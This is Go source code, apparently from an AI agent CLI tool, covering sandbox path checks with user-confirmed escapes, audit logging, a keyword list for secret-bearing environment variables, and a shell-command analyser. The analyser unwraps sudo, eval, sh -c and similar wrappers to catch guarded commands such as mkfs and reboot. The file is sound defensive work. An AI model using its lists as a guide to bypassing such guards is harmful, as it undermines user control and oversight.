package runtime

import (
	"bufio"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"time"

	internalconfig "snz1.cn/gitrepo/dp/ai/taiyi/taiyiflow-cli/internal/config"
	"snz1.cn/gitrepo/dp/ai/taiyi/taiyiflow-cli/internal/skills"
)

type sandboxEscapeError struct {
	ResolvedPath string
}

func (e sandboxEscapeError) Error() string {
	return fmt.Sprintf("路径超出当前工作目录访问范围: %s", e.ResolvedPath)
}

func isSandboxEscapeError(err error) (sandboxEscapeError, bool) {
	var target sandboxEscapeError
	if errors.As(err, &target) {
		return target, true
	}
	return sandboxEscapeError{}, false
}

func (r *ClientRuntime) resolveAllowedDirectoryWithPolicy(config internalconfig.Config, requested string) (string, error) {
	resolved, err := r.resolveAllowedPathWithPolicy(config, requested, false)
	if err == nil {
		info, statErr := os.Stat(resolved)
		if statErr == nil {
			if info.IsDir() {
				return resolved, nil
			}
			return "", newToolError("PARAM_ERROR", "“%s”是一个文件", resolved)
		}
	}
	if fallback, ok := resolveSkillScopedPath(config, requested, true, false); ok {
		resolvedFallback, fallbackErr := r.resolveAllowedPathWithPolicy(config, fallback, false)
		if fallbackErr == nil {
			info, statErr := os.Stat(resolvedFallback)
			if statErr == nil {
				if info.IsDir() {
					return resolvedFallback, nil
				}
				return "", newToolError("PARAM_ERROR", "“%s”是一个文件", resolvedFallback)
			}
		}
	}
	if err != nil {
		return "", err
	}
	return "", newToolError("EXECUTION_FAILED", "“%s”目录不存在", resolved)
}

func (r *ClientRuntime) resolveAllowedFilePathWithPolicy(config internalconfig.Config, requested string, allowCreate bool) (string, error) {
	resolved, err := r.resolveAllowedPathWithPolicy(config, requested, allowCreate)
	if err == nil {
		if allowCreate {
			return resolved, nil
		}
		info, statErr := os.Stat(resolved)
		if statErr == nil {
			if info.IsDir() {
				return "", newToolError("PARAM_ERROR", "“%s”是一个目录", resolved)
			}
			return resolved, nil
		}
	}
	if fallback, ok := resolveSkillScopedPath(config, requested, false, allowCreate); ok {
		resolvedFallback, fallbackErr := r.resolveAllowedPathWithPolicy(config, fallback, allowCreate)
		if fallbackErr == nil {
			if allowCreate {
				return resolvedFallback, nil
			}
			info, statErr := os.Stat(resolvedFallback)
			if statErr == nil {
				if info.IsDir() {
					return "", newToolError("PARAM_ERROR", "“%s”是一个目录", resolvedFallback)
				}
				return resolvedFallback, nil
			}
		}
	}
	if err != nil {
		return "", err
	}
	if allowCreate {
		return resolved, nil
	}
	return "", newToolError("EXECUTION_FAILED", "“%s”文件不存在", resolved)
}

func (r *ClientRuntime) resolveAllowedPathWithPolicy(config internalconfig.Config, requested string, allowCreate bool) (string, error) {
	resolved, err := resolveAllowedPath(config, requested, allowCreate)
	if err != nil {
		escapeErr, ok := isSandboxEscapeError(err)
		if !ok {
			return "", err
		}
		effectivePolicy := strings.TrimSpace(config.SandboxEscapePolicy)
		if override := strings.TrimSpace(r.sandboxEscapePolicyOverride); override != "" {
			effectivePolicy = internalconfig.NormalizeSandboxEscapePolicy(override)
		}
		switch internalconfig.NormalizeSandboxEscapePolicy(effectivePolicy) {
		case internalconfig.SandboxEscapePolicyAllow:
			bypassConfig := config
			bypassConfig.SandboxEscapePolicy = internalconfig.SandboxEscapePolicyAllow
			resolved, err = resolveAllowedPath(bypassConfig, requested, allowCreate)
			if err != nil {
				return "", err
			}
		case internalconfig.SandboxEscapePolicyDeny:
			return "", newToolError("PERMISSION_DENIED", "“%s”超出当前工作目录访问范围，已按策略拒绝访问", escapeErr.ResolvedPath)
		default:
			approved, interactive, confirmErr := r.confirmSandboxEscapePath(escapeErr.ResolvedPath)
			if confirmErr != nil {
				return "", confirmErr
			}
			if !approved {
				if !interactive {
					return "", newToolError("PERMISSION_DENIED", "“%s”超出当前工作目录访问范围，请使用--allow参数允许访问", escapeErr.ResolvedPath)
				}
				return "", newToolError("PERMISSION_DENIED", "“%s”超出当前工作目录访问范围，用户拒绝访问", escapeErr.ResolvedPath)
			}
			bypassConfig := config
			bypassConfig.SandboxEscapePolicy = internalconfig.SandboxEscapePolicyAllow
			resolved, err = resolveAllowedPath(bypassConfig, requested, allowCreate)
			if err != nil {
				return "", err
			}
		}
	}
	return resolved, nil
}

// readStdinWithTimeout 从 stdin 读取一行，超时后返回空字符串和 nil error。
// timeoutSeconds <= 0 表示不启用超时。
func (r *ClientRuntime) readStdinWithTimeout(timeoutSeconds int) (string, error) {
	if timeoutSeconds <= 0 {
		reader := bufio.NewReader(r.stdin)
		line, err := reader.ReadString('\n')
		return line, err
	}
	type readResult struct {
		line string
		err  error
	}
	ch := make(chan readResult, 1)
	go func() {
		reader := bufio.NewReader(r.stdin)
		line, err := reader.ReadString('\n')
		ch <- readResult{line: line, err: err}
	}()
	select {
	case res := <-ch:
		return res.line, res.err
	case <-time.After(time.Duration(timeoutSeconds) * time.Second):
		fmt.Fprintf(r.stdout, "\n⏱ 等待用户确认超时（%d 秒），已自动拒绝。\n", timeoutSeconds)
		return "", nil
	}
}

func (r *ClientRuntime) confirmSandboxEscapePath(path string) (bool, bool, error) {
	if !r.interactivePromptsEnabled {
		return false, false, nil
	}
	if r.sandboxEscapeConfirmer != nil {
		approved, err := r.sandboxEscapeConfirmer(path)
		if err != nil {
			return false, true, err
		}
		return approved, true, nil
	}
	fmt.Fprintf(r.stdout, "\n[路径越界确认]\n目标路径位于当前工作目录外: %s\n是否允许本次访问？[y/N]: ", path)
	answerLine, err := r.readStdinWithTimeout(r.toolConfirmTimeoutSeconds)
	if err != nil {
		if errors.Is(err, io.EOF) {
			answer := strings.TrimSpace(strings.ToLower(answerLine))
			if answer == "y" || answer == "yes" {
				return true, false, nil
			}
			return false, false, nil
		}
		return false, true, fmt.Errorf("读取路径确认输入失败: %w", err)
	}
	answer := strings.TrimSpace(strings.ToLower(answerLine))
	return answer == "y" || answer == "yes", true, nil
}

func resolveAllowedPath(config internalconfig.Config, requested string, allowCreate bool) (string, error) {
	baseDir, err := resolveBaseDirectory(config.Workdir, "")
	if err != nil {
		return "", newToolError("EXECUTION_FAILED", "%v", err)
	}
	baseDir, err = resolveWithExistingParent(baseDir)
	if err != nil {
		return "", newToolError("PARAM_ERROR", "解析工作目录失败: %v", err)
	}
	target := strings.TrimSpace(requested)
	if target == "" {
		target = baseDir
	} else {
		expanded, err := expandTildePath(target)
		if err != nil {
			return "", newToolError("PARAM_ERROR", "“%s”解析路径失败: %v", target, err)
		}
		target = expanded
	}
	if !filepath.IsAbs(target) {
		target = filepath.Join(baseDir, target)
	}
	resolved, err := filepath.Abs(target)
	if err != nil {
		return "", newToolError("PARAM_ERROR", "“%s”解析路径失败: %v", target, err)
	}
	resolved, err = resolveWithExistingParent(resolved)
	if err != nil {
		return "", newToolError("PARAM_ERROR", "“%s”解析路径失败: %v", target, err)
	}
	if isSensitivePath(resolved) {
		return "", newToolError("PERMISSION_DENIED", "“%s”属于受保护目录", resolved)
	}
	allowedRoots, err := resolveSandboxRoots(config, baseDir)
	if err != nil {
		return "", err
	}
	for _, root := range allowedRoots {
		if isWithinRoot(resolved, root) {
			if allowCreate {
				parent := filepath.Dir(resolved)
				if !isWithinRoot(parent, root) {
					break
				}
			}
			return resolved, nil
		}
	}
	if internalconfig.NormalizeSandboxEscapePolicy(config.SandboxEscapePolicy) == internalconfig.SandboxEscapePolicyAllow {
		return resolved, nil
	}
	return "", sandboxEscapeError{ResolvedPath: resolved}
}

func resolveSandboxRoots(config internalconfig.Config, baseDir string) ([]string, error) {
	roots := []string{}
	seen := map[string]struct{}{}
	appendRoot := func(root string) error {
		trimmed := strings.TrimSpace(root)
		if trimmed == "" {
			return nil
		}
		expanded, err := expandTildePath(trimmed)
		if err != nil {
			return newToolError("PARAM_ERROR", "解析可访问外部资源目录失败: %v", err)
		}
		if !filepath.IsAbs(expanded) {
			expanded = filepath.Join(baseDir, expanded)
		}
		resolved, err := filepath.Abs(expanded)
		if err != nil {
			return newToolError("PARAM_ERROR", "解析可访问外部资源目录失败: %v", err)
		}
		resolved, err = resolveWithExistingParent(resolved)
		if err != nil {
			return newToolError("PARAM_ERROR", "解析可访问外部资源目录路径失败: %v", err)
		}
		if _, ok := seen[resolved]; ok {
			return nil
		}
		seen[resolved] = struct{}{}
		roots = append(roots, resolved)
		return nil
	}
	if err := appendRoot(baseDir); err != nil {
		return nil, err
	}
	for _, item := range config.SandboxRoots {
		if err := appendRoot(item); err != nil {
			return nil, err
		}
	}
	if items, _, err := skills.Discover(config); err == nil {
		for _, item := range items {
			if err := appendRoot(strings.TrimSpace(item.RootDir)); err != nil {
				return nil, err
			}
			if err := appendRoot(skillDirectory(item)); err != nil {
				return nil, err
			}
		}
	}
	// 始终允许访问系统临时目录，无需审核。
	// os.TempDir() 跨平台返回系统临时目录：
	//   macOS: $TMPDIR（通常 /var/folders/...），回退 /tmp
	//   Linux: /tmp
	//   Windows: %TEMP%（通常 C:\Users\<user>\AppData\Local\Temp）
	if tempDir := strings.TrimSpace(os.TempDir()); tempDir != "" {
		if err := appendRoot(tempDir); err != nil {
			return nil, err
		}
	}
	// 始终允许访问 CLI 根目录（~/.snz1dp 或 $SNZ1DP_HOME），无需审核。
	// 该目录包含技能包、内置技能、配置文件、审计日志、浏览器/桌面截图等子目录，
	// 均为 CLI 自身产物，不涉及用户工作区数据。
	if rootDir, err := internalconfig.DefaultRootDir(); err == nil {
		if err := appendRoot(rootDir); err != nil {
			return nil, err
		}
	}
	return roots, nil
}

func resolveSkillScopedPath(config internalconfig.Config, requested string, wantDirectory bool, allowCreate bool) (string, bool) {
	trimmed := strings.TrimSpace(requested)
	if trimmed == "" {
		return "", false
	}
	expanded, err := expandTildePath(trimmed)
	if err != nil || filepath.IsAbs(expanded) {
		return "", false
	}
	items, _, err := skills.Discover(config)
	if err != nil || len(items) == 0 {
		return "", false
	}
	requestedPath := filepath.ToSlash(expanded)
	segments := strings.Split(requestedPath, "/")
	seen := map[string]struct{}{}
	matches := []string{}
	for _, item := range items {
		skillDir := skillDirectory(item)
		if skillDir == "" {
			continue
		}
		for _, candidate := range skillPathCandidates(item, skillDir, requestedPath, segments) {
			candidate = filepath.Clean(candidate)
			if _, ok := seen[candidate]; ok {
				continue
			}
			seen[candidate] = struct{}{}
			if skillPathCandidateMatches(candidate, wantDirectory, allowCreate) {
				matches = append(matches, candidate)
			}
		}
	}
	if len(matches) != 1 {
		return "", false
	}
	return matches[0], true
}

func skillPathCandidates(item skills.Skill, skillDir string, requestedPath string, segments []string) []string {
	candidates := []string{filepath.Join(skillDir, filepath.FromSlash(requestedPath))}
	if rest, ok := stripSkillAliasFromPath(item, segments); ok {
		candidate := skillDir
		if rest != "" {
			candidate = filepath.Join(skillDir, filepath.FromSlash(rest))
		}
		candidates = append(candidates, candidate)
	}
	return candidates
}

func stripSkillAliasFromPath(item skills.Skill, segments []string) (string, bool) {
	if len(segments) == 0 {
		return "", false
	}
	first := strings.TrimSpace(segments[0])
	if first == "" {
		return "", false
	}
	for _, alias := range skillAliases(item) {
		if strings.EqualFold(alias, first) {
			return strings.Join(segments[1:], "/"), true
		}
	}
	return "", false
}

func skillAliases(item skills.Skill) []string {
	values := []string{}
	seen := map[string]struct{}{}
	for _, candidate := range []string{
		strings.TrimSpace(item.Name),
		filepath.Base(strings.TrimSpace(item.RelativeDir)),
		filepath.Base(filepath.Dir(strings.TrimSpace(item.Path))),
	} {
		trimmed := strings.TrimSpace(candidate)
		if trimmed == "" || trimmed == "." || strings.Contains(trimmed, "/") || strings.Contains(trimmed, `\\`) {
			continue
		}
		key := strings.ToLower(trimmed)
		if _, ok := seen[key]; ok {
			continue
		}
		seen[key] = struct{}{}
		values = append(values, trimmed)
	}
	return values
}

func skillDirectory(item skills.Skill) string {
	if path := strings.TrimSpace(item.Path); path != "" {
		return filepath.Clean(filepath.Dir(path))
	}
	rootDir := strings.TrimSpace(item.RootDir)
	relativeDir := strings.TrimSpace(item.RelativeDir)
	if rootDir != "" && relativeDir != "" {
		return filepath.Clean(filepath.Join(rootDir, filepath.FromSlash(relativeDir)))
	}
	if rootDir != "" {
		return filepath.Clean(rootDir)
	}
	return ""
}

func skillPathCandidateMatches(candidate string, wantDirectory bool, allowCreate bool) bool {
	if allowCreate {
		parent := candidate
		if !wantDirectory {
			parent = filepath.Dir(candidate)
		}
		_, err := resolveWithExistingParent(parent)
		return err == nil
	}
	info, err := os.Stat(candidate)
	if err != nil {
		return false
	}
	if wantDirectory {
		return info.IsDir()
	}
	return !info.IsDir()
}

func expandTildePath(path string) (string, error) {
	trimmed := strings.TrimSpace(path)
	if trimmed == "" || trimmed[0] != '~' {
		return trimmed, nil
	}
	if trimmed != "~" && !strings.HasPrefix(trimmed, "~/") && !strings.HasPrefix(trimmed, "~\\") {
		return trimmed, nil
	}
	homeDir, err := os.UserHomeDir()
	if err != nil {
		return "", err
	}
	if trimmed == "~" {
		return homeDir, nil
	}
	relative := strings.TrimPrefix(strings.TrimPrefix(trimmed[1:], "/"), `\`)
	if relative == "" {
		return homeDir, nil
	}
	parts := strings.FieldsFunc(relative, func(r rune) bool {
		return r == '/' || r == '\\'
	})
	return filepath.Join(append([]string{homeDir}, parts...)...), nil
}

func resolveWithExistingParent(target string) (string, error) {
	current := target
	missing := []string{}
	for {
		if _, err := os.Lstat(current); err == nil {
			resolved, err := filepath.EvalSymlinks(current)
			if err != nil {
				return "", err
			}
			for index := len(missing) - 1; index >= 0; index-- {
				resolved = filepath.Join(resolved, missing[index])
			}
			return resolved, nil
		}
		parent := filepath.Dir(current)
		if parent == current {
			break
		}
		missing = append(missing, filepath.Base(current))
		current = parent
	}
	return target, nil
}

func isWithinRoot(target string, root string) bool {
	relative, err := filepath.Rel(root, target)
	if err != nil {
		return false
	}
	if relative == "." {
		return true
	}
	return !strings.HasPrefix(relative, "..") && relative != ".."
}

func isSensitivePath(target string) bool {
	// 解析符号链接，确保 /private/etc/* 等链接路径也能被拦截。
	cleanTarget, err := filepath.EvalSymlinks(target)
	if err != nil {
		cleanTarget = target
	}
	for _, item := range sensitivePaths() {
		if isWithinRoot(cleanTarget, item) || cleanTarget == item {
			return true
		}
	}
	return false
}

func appendAuditLog(config internalconfig.Config, action string, payload map[string]any) error {
	if !config.AuditEnabled {
		return nil
	}
	auditPath, err := internalconfig.DefaultAuditLogPath()
	if err != nil {
		return err
	}
	if err := os.MkdirAll(filepath.Dir(auditPath), 0o755); err != nil {
		return err
	}
	record := map[string]any{
		"timestamp": time.Now().Format(time.RFC3339),
		"action":    action,
		"payload":   payload,
	}
	encoded, err := json.Marshal(record)
	if err != nil {
		return err
	}
	file, err := os.OpenFile(auditPath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		return err
	}
	defer file.Close()
	_, err = file.WriteString(string(encoded) + "\n")
	return err
}

func sanitizeEnvOverrides(overrides map[string]string) map[string]string {
	result := map[string]string{}
	for key, value := range overrides {
		if strings.TrimSpace(key) == "" {
			continue
		}
		result[key] = value
	}
	return result
}

func isSensitiveEnvKey(key string) bool {
	upper := strings.ToUpper(strings.TrimSpace(key))
	if upper == "PATH" || strings.HasSuffix(upper, "PATH") {
		return false
	}
	keywords := []string{"API_KEY", "TOKEN", "SECRET", "PASSWORD", "PRIVATE_KEY", "ACCESS_KEY", "SESSION_KEY"}
	for _, keyword := range keywords {
		if strings.Contains(upper, keyword) {
			return true
		}
	}
	return false
}

// 包装命令与 shell 关键字之后还会出现真正的命令；解释器带 -c 时其后的字符串也是命令。
// 这些段内的每个词都按命令位置检查，避免经包装绕过。
var commandWrapperNames = map[string]bool{
	"sudo": true, "doas": true, "nohup": true, "nice": true, "time": true, "env": true,
	"exec": true, "command": true, "builtin": true, "xargs": true, "watch": true,
	"strace": true, "timeout": true, "eval": true,
	"then": true, "else": true, "elif": true, "if": true, "while": true, "until": true, "do": true,
}

var commandInterpreterNames = map[string]bool{
	"sh": true, "bash": true, "zsh": true, "dash": true, "ksh": true,
	"python": true, "python3": true, "perl": true, "ruby": true, "node": true, "php": true,
}

// commandNameTokens 返回 preview（已转小写）中处于命令位置的词：每个命令段的首个词，
// 跳过 VAR=value 前缀；包装命令、shell 关键字或带 -c 的解释器所在的段，其后的词也算命令位置。
func commandNameTokens(preview string) []string {
	var tokens []string
	for _, segment := range strings.FieldsFunc(preview, func(r rune) bool {
		switch r {
		case ';', '&', '|', '\n', '\r', '(', ')', '`', '{', '}':
			return true
		}
		return false
	}) {
		words := strings.Fields(segment)
		index := 0
		for index < len(words) && isEnvAssignmentWord(words[index]) {
			index++
		}
		if index >= len(words) {
			continue
		}
		head := normalizeCommandWord(words[index])
		if commandWrapperNames[head] || (commandInterpreterNames[head] && hasCommandFlag(words[index+1:], 'c')) {
			words = words[index:]
		} else {
			words = words[index : index+1]
		}
		for _, word := range words {
			if token := normalizeCommandWord(word); token != "" {
				tokens = append(tokens, token)
			}
		}
	}
	return tokens
}

func isEnvAssignmentWord(word string) bool {
	equal := strings.IndexByte(word, '=')
	if equal <= 0 || strings.ContainsAny(word[:equal], "/\"'") {
		return false
	}
	for _, r := range word[:equal] {
		if !(r >= 'a' && r <= 'z' || r >= '0' && r <= '9' || r == '_') {
			return false
		}
	}
	return true
}

func hasCommandFlag(words []string, flag byte) bool {
	for _, word := range words {
		if len(word) > 1 && word[0] == '-' && word[1] != '-' && strings.IndexByte(word[1:], flag) >= 0 {
			return true
		}
	}
	return false
}

// normalizeCommandWord 去掉引号并取路径末段，使 "/sbin/shutdown"、'"reboot"' 也能按命令名比较。
func normalizeCommandWord(word string) string {
	word = strings.Trim(word, "\"'")
	if cut := strings.LastIndexByte(word, '/'); cut >= 0 {
		word = word[cut+1:]
	}
	return word
}

// matchCommandName 返回 preview 命令位置上第一个命中 names 的命令名，未命中返回空串。
// mkfs 同时覆盖 mkfs.ext4 这类带文件系统后缀的变体。
func matchCommandName(preview string, names ...string) string {
	for _, token := range commandNameTokens(preview) {
		for _, name := range names {
			if token == name || (name == "mkfs" && strings.HasPrefix(token, "mkfs.")) {
				return name
			}
		}
	}
	return ""
}

// ========== 包装命令展开与间接执行守卫（对齐 Electron 端 shell-command-analysis.js 与 security.js） ==========

// maxNestedScriptDepth 是脚本字符串（sh -c、watch、eval 等经空格拼接后交给 sh -c 的内容）重新分词的嵌套上限。
// 超出后剩余内容无法核实，按无法完整检查拒绝；argv 逐层展开（xargs rm 等不重新分词）不占用嵌套预算。
const maxNestedScriptDepth = 16

// commandCandidate 是命令结构分析得到的一个处于命令位置的命令：base 为去掉路径与引号的小写命令名。
type commandCandidate struct {
	base string
	args []string
}

// commandAnalysis 是按包装命令展开后的命令结构。
type commandAnalysis struct {
	candidates     []commandCandidate
	envAssignments []string // 命令行内 VAR=value 赋值的变量名（小写）
	truncated      bool     // 嵌套脚本超出上限，仍有内容未检查
}

// commandValueWrapperSpec 描述执行其后命令的包装命令：short/long 为需要单独取值的选项，
// positional 为命令前需跳过的位置参数个数，shell 表示其后的参数经空格拼接后交给 sh -c 执行。
type commandValueWrapperSpec struct {
	short      string
	long       []string
	positional int
	shell      bool
}

var commandValueWrappers = map[string]commandValueWrapperSpec{
	"xargs":   {short: "ILnPsdEaeJRS", long: []string{"arg-file", "delimiter", "eof", "ignore-case", "max-lines", "max-args", "max-procs", "size"}},
	"timeout": {short: "sk", long: []string{"signal", "kill-after"}, positional: 1},
	"nice":    {short: "n", long: []string{"adjustment"}},
	"doas":    {short: "uC", long: []string{"user", "config"}},
	"strace":  {short: "abeopsSuI", long: []string{"output", "expr", "attach", "string-limit", "user", "columns", "interruptible", "sort-summary"}},
	"watch":   {short: "n", long: []string{"interval"}, shell: true},
	"sudo":    {short: "ugpCDrTtU", long: []string{"user", "group", "host", "prompt", "chdir", "role", "type", "timeout", "other-user"}},
}

// commandOnlyWrappers 之后直接跟命令、且选项不取值（个别除外）的包装命令。
var commandOnlyWrappers = map[string]bool{
	"command": true, "exec": true, "nohup": true, "time": true, "builtin": true,
}

// appletWrappers 是多调用二进制：第一个非选项参数是要执行的内置命令；busybox 的 -c 交给 sh -c 执行。
var appletWrappers = map[string]bool{"busybox": true, "toybox": true}

// shellScriptHosts 是带 -c 时把其后字符串交给 shell 执行的解释器。
var shellScriptHosts = map[string]bool{"sh": true, "bash": true, "zsh": true, "dash": true, "ksh": true}

// unwrappedCommand 是包装命令展开后的内容：isScript 为 true 时 script 交给 sh -c 执行，否则 executable/args 是被包装的命令。
type unwrappedCommand struct {
	isScript   bool
	script     string
	executable string
	args       []string
}

// analyzeCommandStructure 把命令预览按操作符切成命令段，跳过行内变量赋值，并逐层展开包装命令，
// 得到所有处于命令位置的命令及其参数；同时记录行内赋值的环境变量名。
func analyzeCommandStructure(preview string) commandAnalysis {
	analysis := commandAnalysis{}
	analysis.visitRaw(preview, 0)
	return analysis
}

func (a *commandAnalysis) visitRaw(raw string, depth int) {
	for _, words := range splitShellSegments(raw) {
		index := 0
		for index < len(words) && isEnvAssignmentWord(words[index]) {
			a.recordEnvAssignment(words[index])
			index++
		}
		if index >= len(words) {
			continue
		}
		a.visit(words[index], words[index+1:], depth)
	}
}

func (a *commandAnalysis) visit(executable string, args []string, depth int) {
	// 包装命令展开后仍可能带着 VAR=value 前缀（如 time FOO=bar ls、sh -c "FOO=bar ls" 重新分词后的段），
	// 赋值不占命令位，记录后继续取真正的命令。
	for isEnvAssignmentWord(executable) {
		a.recordEnvAssignment(executable)
		if len(args) == 0 {
			return
		}
		executable, args = args[0], args[1:]
	}
	base := normalizeCommandWord(executable)
	if base == "" {
		return
	}
	a.candidates = append(a.candidates, commandCandidate{base: base, args: args})
	if script, ok := shellScriptArgument(base, args); ok {
		a.visitScript(script, depth)
		return
	}
	if base == "export" {
		for _, word := range args {
			if isEnvAssignmentWord(word) {
				a.recordEnvAssignment(word)
			}
		}
		return
	}
	if base == "eval" {
		a.visitScript(strings.Join(args, " "), depth)
		return
	}
	var unwrapped *unwrappedCommand
	switch {
	case base == "env":
		unwrapped = unwrapEnvWrapper(args, a)
	case commandOnlyWrappers[base]:
		unwrapped = unwrapCommandWrapper(base, args)
	case isCommandValueWrapper(base):
		unwrapped = unwrapValueWrapper(base, args)
	case appletWrappers[base]:
		unwrapped = unwrapAppletWrapper(base, args)
	}
	if unwrapped == nil {
		return
	}
	if unwrapped.isScript {
		a.visitScript(unwrapped.script, depth)
		return
	}
	a.visit(unwrapped.executable, unwrapped.args, depth)
}

func (a *commandAnalysis) visitScript(script string, depth int) {
	if strings.TrimSpace(script) == "" {
		return
	}
	if depth >= maxNestedScriptDepth {
		a.truncated = true
		return
	}
	a.visitRaw(script, depth+1)
}

func (a *commandAnalysis) recordEnvAssignment(word string) {
	equal := strings.IndexByte(word, '=')
	if equal <= 0 {
		return
	}
	a.envAssignments = append(a.envAssignments, word[:equal])
}

// shellScriptArgument 返回 shell 解释器 -c（或含 c 的短选项组合）后的脚本字符串。
func shellScriptArgument(base string, args []string) (string, bool) {
	if !shellScriptHosts[base] {
		return "", false
	}
	for index := 0; index < len(args); index++ {
		arg := args[index]
		if arg != "-c" && !isShortFlagWith(arg, 'c') {
			continue
		}
		if index+1 >= len(args) {
			return "", false
		}
		return args[index+1], true
	}
	return "", false
}

func isShortFlagWith(arg string, flag byte) bool {
	if len(arg) < 3 || arg[0] != '-' {
		return false
	}
	for index := 1; index < len(arg); index++ {
		c := arg[index]
		if !(c >= 'a' && c <= 'z') {
			return false
		}
	}
	return strings.IndexByte(arg, flag) >= 0
}

// unwrapEnvWrapper 跳过 env 的选项与 VAR=value 参数，-S 之后的参数拼接为脚本。
func unwrapEnvWrapper(args []string, analysis *commandAnalysis) *unwrappedCommand {
	index := 0
loop:
	for index < len(args) {
		token := args[index]
		switch {
		case token == "--":
			index++
			break loop
		case isEnvAssignmentWord(token):
			analysis.recordEnvAssignment(token)
			index++
		case token == "-u" || token == "--unset" || token == "-C" || token == "--chdir":
			index += 2
		case token == "-S" || token == "--split-string":
			return &unwrappedCommand{isScript: true, script: strings.Join(args[index+1:], " ")}
		case strings.HasPrefix(token, "-"):
			index++
		default:
			break loop
		}
	}
	if index >= len(args) {
		return nil
	}
	return &unwrappedCommand{executable: args[index], args: args[index+1:]}
}

func unwrapCommandWrapper(base string, args []string) *unwrappedCommand {
	index := 0
loop:
	for index < len(args) {
		token := args[index]
		if token == "--" {
			index++
			break loop
		}
		takesValue := (base == "exec" && token == "-a") ||
			(base == "time" && (token == "-o" || token == "--output" || token == "-f" || token == "--format"))
		if takesValue {
			index += 2
			continue
		}
		if strings.HasPrefix(token, "-") {
			index++
			continue
		}
		break loop
	}
	if index >= len(args) {
		return nil
	}
	return &unwrappedCommand{executable: args[index], args: args[index+1:]}
}

func unwrapValueWrapper(base string, args []string) *unwrappedCommand {
	spec := commandValueWrappers[base]
	index := 0
loop:
	for index < len(args) {
		token := args[index]
		if token == "--" {
			index++
			break loop
		}
		if strings.HasPrefix(token, "--") {
			if !strings.Contains(token, "=") && containsString(spec.long, token[2:]) {
				index += 2
			} else {
				index++
			}
			continue
		}
		if len(token) > 1 && token[0] == '-' {
			if len(token) == 2 && strings.IndexByte(spec.short, token[1]) >= 0 {
				index += 2
			} else {
				index++
			}
			continue
		}
		break loop
	}
	index += spec.positional
	if index >= len(args) {
		return nil
	}
	rest := args[index:]
	if spec.shell {
		return &unwrappedCommand{isScript: true, script: strings.Join(rest, " ")}
	}
	return &unwrappedCommand{executable: rest[0], args: rest[1:]}
}

func unwrapAppletWrapper(base string, args []string) *unwrappedCommand {
	if base == "busybox" && len(args) > 0 && args[0] == "-c" {
		return &unwrappedCommand{isScript: true, script: strings.Join(args[1:], " ")}
	}
	if len(args) == 0 || strings.HasPrefix(args[0], "-") {
		return nil
	}
	return &unwrappedCommand{executable: args[0], args: args[1:]}
}

func isCommandValueWrapper(base string) bool {
	_, ok := commandValueWrappers[base]
	return ok
}

func containsString(items []string, item string) bool {
	for _, candidate := range items {
		if candidate == item {
			return true
		}
	}
	return false
}

type shellHeredoc struct {
	delimiter string
	stripTabs bool
	endIndex  int
}

// splitShellSegments 按 shell 操作符（; & | 换行、括号、反引号、花括号）把命令行切成命令段，
// 返回每段去掉引号与转义后的词。引号内的操作符不切分；注释与 heredoc 正文不进入任何段，
// heredoc 操作符本身保留为一个词。
func splitShellSegments(raw string) [][]string {
	var segments [][]string
	var words []string
	var current strings.Builder
	started := false
	var quote byte
	var pending []shellHeredoc

	pushToken := func() {
		if !started {
			return
		}
		words = append(words, current.String())
		current.Reset()
		started = false
	}
	pushSegment := func() {
		pushToken()
		if len(words) > 0 {
			segments = append(segments, words)
			words = nil
		}
	}

	for index := 0; index < len(raw); index++ {
		char := raw[index]
		var next byte
		if index+1 < len(raw) {
			next = raw[index+1]
		}

		if quote == '\'' {
			if char == '\'' {
				quote = 0
			} else {
				current.WriteByte(char)
			}
			started = true
			continue
		}
		if quote == '"' {
			switch {
			case char == '"':
				quote = 0
				started = true
			case char == '\\' && index+1 < len(raw):
				if next == '\n' {
					index++
					continue
				}
				current.WriteByte(next)
				index++
				started = true
			default:
				current.WriteByte(char)
				started = true
			}
			continue
		}

		switch {
		case char == '\'' || char == '"':
			quote = char
			started = true
		case char == '#' && !started:
			if lineEnd := strings.IndexByte(raw[index:], '\n'); lineEnd >= 0 {
				index += lineEnd - 1
			} else {
				index = len(raw) - 1
			}
		case char == '\\':
			if next == '\n' {
				index++
				continue
			}
			started = true
			if index+1 < len(raw) {
				current.WriteByte(next)
				index++
			} else {
				current.WriteByte(char)
			}
		case char == '$' && next == '\'':
			started = true
			index += 2
			for index < len(raw) && raw[index] != '\'' {
				if raw[index] == '\\' && index+1 < len(raw) {
					current.WriteByte(raw[index+1])
					index += 2
					continue
				}
				current.WriteByte(raw[index])
				index++
			}
		case char == ' ' || char == '\t' || char == '\r':
			pushToken()
		case char == '\n' || char == ';':
			if char == ';' && next == ';' {
				index++
			}
			pushSegment()
			if char == '\n' && len(pending) > 0 {
				index = skipHeredocBodies(raw, index, pending)
				pending = nil
			}
		case char == '|' || char == '(' || char == ')' || char == '`' || char == '{' || char == '}':
			if char == '|' && next == '|' {
				index++
			}
			pushSegment()
		case char == '&':
			var previous byte
			if index > 0 {
				previous = raw[index-1]
			}
			if previous == '>' || next == '>' {
				current.WriteByte(char)
				started = true
				continue
			}
			if next == '&' {
				index++
			}
			pushSegment()
		case char == '<' && next == '<' && (index+2 >= len(raw) || raw[index+2] != '<') && (index == 0 || raw[index-1] != '<'):
			if heredoc, ok := parseShellHeredoc(raw, index+2); ok {
				current.WriteString("<<")
				if heredoc.stripTabs {
					current.WriteByte('-')
				}
				current.WriteString(heredoc.delimiter)
				started = true
				pending = append(pending, heredoc)
				index = heredoc.endIndex
			} else {
				current.WriteByte(char)
				started = true
			}
		default:
			current.WriteByte(char)
			started = true
		}
	}
	pushToken()
	if len(words) > 0 {
		segments = append(segments, words)
	}
	return segments
}

// parseShellHeredoc 解析 << 或 <<- 之后直到空白或操作符为止的定界符，endIndex 指向定界符的最后一个字符。
func parseShellHeredoc(raw string, start int) (shellHeredoc, bool) {
	heredoc := shellHeredoc{}
	index := start
	if index < len(raw) && raw[index] == '-' {
		heredoc.stripTabs = true
		index++
	}
	for index < len(raw) && (raw[index] == ' ' || raw[index] == '\t') {
		index++
	}
	var delimiter strings.Builder
	var quote byte
	for index < len(raw) {
		char := raw[index]
		if quote != 0 {
			if char == quote {
				quote = 0
			} else {
				delimiter.WriteByte(char)
			}
			index++
			continue
		}
		switch {
		case char == '\'' || char == '"':
			quote = char
			index++
		case char == '\\':
			index++
			if index < len(raw) {
				delimiter.WriteByte(raw[index])
				index++
			}
		case strings.IndexByte(" \t\r\n;|&<>()", char) >= 0:
